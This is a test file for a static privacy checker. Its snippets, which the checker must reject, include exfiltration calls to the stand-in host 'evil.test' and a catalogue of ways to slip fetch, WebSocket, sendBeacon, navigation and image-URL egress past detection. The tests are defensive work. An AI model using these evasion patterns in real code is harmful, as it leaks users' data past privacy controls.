import { parseSync } from "oxc-parser";
import { describe, expect, it } from "vitest";
import { checkPrivacyNoninterference } from "./privacy.mjs";

const OPFS = "src/features/ocr/api/cache/opfs.ts";
const MODEL = "src/entities/x/model/a.ts";

function parseFixture(rel, code) {
  const { program } = parseSync(rel, code, { sourceType: "module" });
  return { rel, program };
}

function run(code, rel = "src/shared/api/x/a.tsx") {
  const { program, errors } = parseSync(rel, code, { sourceType: "module" });
  expect(errors, code).toEqual([]);
  return checkPrivacyNoninterference([{ rel, program }]);
}

function expectAllRejected(codes, rel) {
  for (const code of codes) {
    expect(run(code, rel).length, code).toBeGreaterThan(0);
  }
}

const FETCH_EVASIONS = [
  "globalThis.fetch(u);",
  "window.fetch(u);",
  "self.window.fetch(u);",
  'globalThis["fetch"](u);',
  "document.defaultView.fetch(u);",
  "const f = fetch; f(u);",
  "const { fetch: f } = globalThis; f(u);",
  "let f; ({ fetch: f } = window);",
  "function g({ fetch: f } = globalThis) { f(u); }",
  "fetch.call(undefined, u);",
  "urls.map(fetch);",
  "(fetch)(u);",
  "(0, fetch)(u);",
  "fetch!(u);",
  "(fetch as F)(u);",
  "fetch?.(u);",
  "const api = { fetch };",
  "declare const fetch: F; fetch(u);",
  "{ const fetch = 1; } fetch(u);",
];

/** [code, text the reported error must contain] */
const FORBIDDEN = [
  ...["XMLHttpRequest", "WebSocketStream", "EventSource", "webkitRTCPeerConnection"].map((name) => [
    `const c = new ${name}(url);`,
    `${name} is forbidden`,
  ]),
  ["fetchLater(url);", "fetchLater is forbidden"],
  ["form.requestSubmit();", "requestSubmit()"],
  ["location.replace(url);", "location"],
  ...["frames", "parent", "top"].map((name) => [
    `const c = new ${name}.WebSocket(url);`,
    "WebSocket is forbidden",
  ]),
  ["const c = new iframe.contentWindow.WebSocket(url);", "WebSocket is forbidden"],
];

describe("security/privacy.mjs", () => {
  it("enforces noninterference (GET-only omit fetch in opfs, bans body/POST/WebSocket/sendBeacon)", () => {
    const unauthorizedFetch = parseFixture("src/app/api/leak.ts", 'fetch("https://evil.test");');
    const postInOpfs = parseFixture(
      "src/features/ocr/api/cache/opfs.ts",
      'fetch(url, { method: "POST", body: "secret", credentials: "omit" });',
    );
    const ws = parseFixture("src/app/api/ws.ts", 'new WebSocket("wss://evil.test");');
    const beacon = parseFixture("src/app/api/b.ts", 'navigator.sendBeacon("https://evil.test");');
    const safeOpfs = parseFixture(
      "src/features/ocr/api/cache/opfs.ts",
      'fetch(url, { mode: "cors", credentials: "omit" });',
    );
    expect(checkPrivacyNoninterference([unauthorizedFetch]).length).toBe(2);
    expect(checkPrivacyNoninterference([postInOpfs]).length).toBe(3);
    expect(checkPrivacyNoninterference([ws]).length).toBe(1);
    expect(checkPrivacyNoninterference([beacon]).length).toBe(1);
    expect(checkPrivacyNoninterference([safeOpfs])).toEqual([]);
  });

  it("reports every value it matches on when the code uses it", () => {
    for (const [code, expected] of FORBIDDEN) {
      const errors = checkPrivacyNoninterference([parseFixture(MODEL, code)], []);
      expect(
        errors.some((error) => error.includes(expected)),
        `${code} -> ${errors}`,
      ).toBe(true);
    }
  });

  it("accepts typeof checks of a forbidden global", () => {
    for (const code of [
      'const has = typeof XMLHttpRequest !== "undefined";',
      'const has = typeof fetch === "function";',
    ]) {
      expect(checkPrivacyNoninterference([parseFixture(MODEL, code)], []), code).toEqual([]);
    }
  });
});

describe("security/privacy.mjs evasions", () => {
  it("rejects aliased fetch even inside the allowed asset fetcher", () => {
    const direct = 'fetch(u, { mode: "cors", credentials: "omit" });';
    expect(run(direct, OPFS)).toEqual([]);
    expectAllRejected(["const f = fetch;", "fetch.call(undefined, u);", "urls.map(fetch);"], OPFS);
  });

  it("rejects fetch options that could carry data", () => {
    expectAllRejected(
      [
        'fetch(new Request(u, { method: "POST", body: s }), { mode: "cors", credentials: "omit" });',
        'fetch(u, { mode: "cors", credentials: "omit", ...init });',
        'fetch(u, { mode: "cors", credentials: "omit", [`body`]: s });',
        'fetch(u, { mode: "cors", credentials: "omit", [key]: s });',
        'fetch(u, { mode: "cors", credentials: "omit", headers: { x: s } });',
        'fetch(u, { mode: "cors", credentials: "omit", method });',
        'fetch(u, { credentials: "omit", mode });',
        'fetch(u, { mode: "cors", signal });',
        'fetch(u, { mode: "cors", credentials: "omit", credentials: "include" });',
        "fetch(`https://e.test/?q=${s}`, { mode: 'cors', credentials: 'omit' });",
      ],
      OPFS,
    );
    const literal = 'fetch(u, { mode: "cors", credentials: "omit" as const, signal });';
    expect(run(literal, OPFS)).toEqual([]);
  });

  it("rejects other egress channels however they are reached", () => {
    expectAllRejected([
      ...FETCH_EVASIONS,
      "new globalThis.WebSocket(u);",
      "const W = WebSocket;",
      "class S extends WebSocket {}",
      "Reflect.construct(WebSocket, [u]);",
      "new WebTransport(u);",
      "new RTCPeerConnection();",
      "importScripts(u);",
      'navigator["sendBeacon"](u, s);',
      "const { sendBeacon } = navigator;",
      "navigator.sendBeacon.call(navigator, u);",
      "window.open(u);",
      "location.href = u;",
      "location = u;",
      "document.location.assign(u);",
      "const l = location;",
      "form.submit();",
      "const g = globalThis;",
      "globalThis[name](u);",
      "const { [name]: f } = window;",
      "const a = <img src={`https://e.test/?q=${s}`} />;",
      'const a = <img src={"https://e.test/?q=" + s} />;',
      "void import(`https://e.test/${s}`);",
    ]);
  });

  it("allows reading location, static URLs, local paths and unrelated open()", () => {
    for (const code of [
      "location.href;",
      'const BASE = "https://e.test"; const u = `${BASE}/a`;',
      "const p = `/${a}/b`;",
      "indexedDB.open(n);",
      "const open = () => 1; open();",
      "const a = <img src={src} />;",
      'window.addEventListener("copy", f);',
    ]) {
      expect(run(code), code).toEqual([]);
    }
  });
});
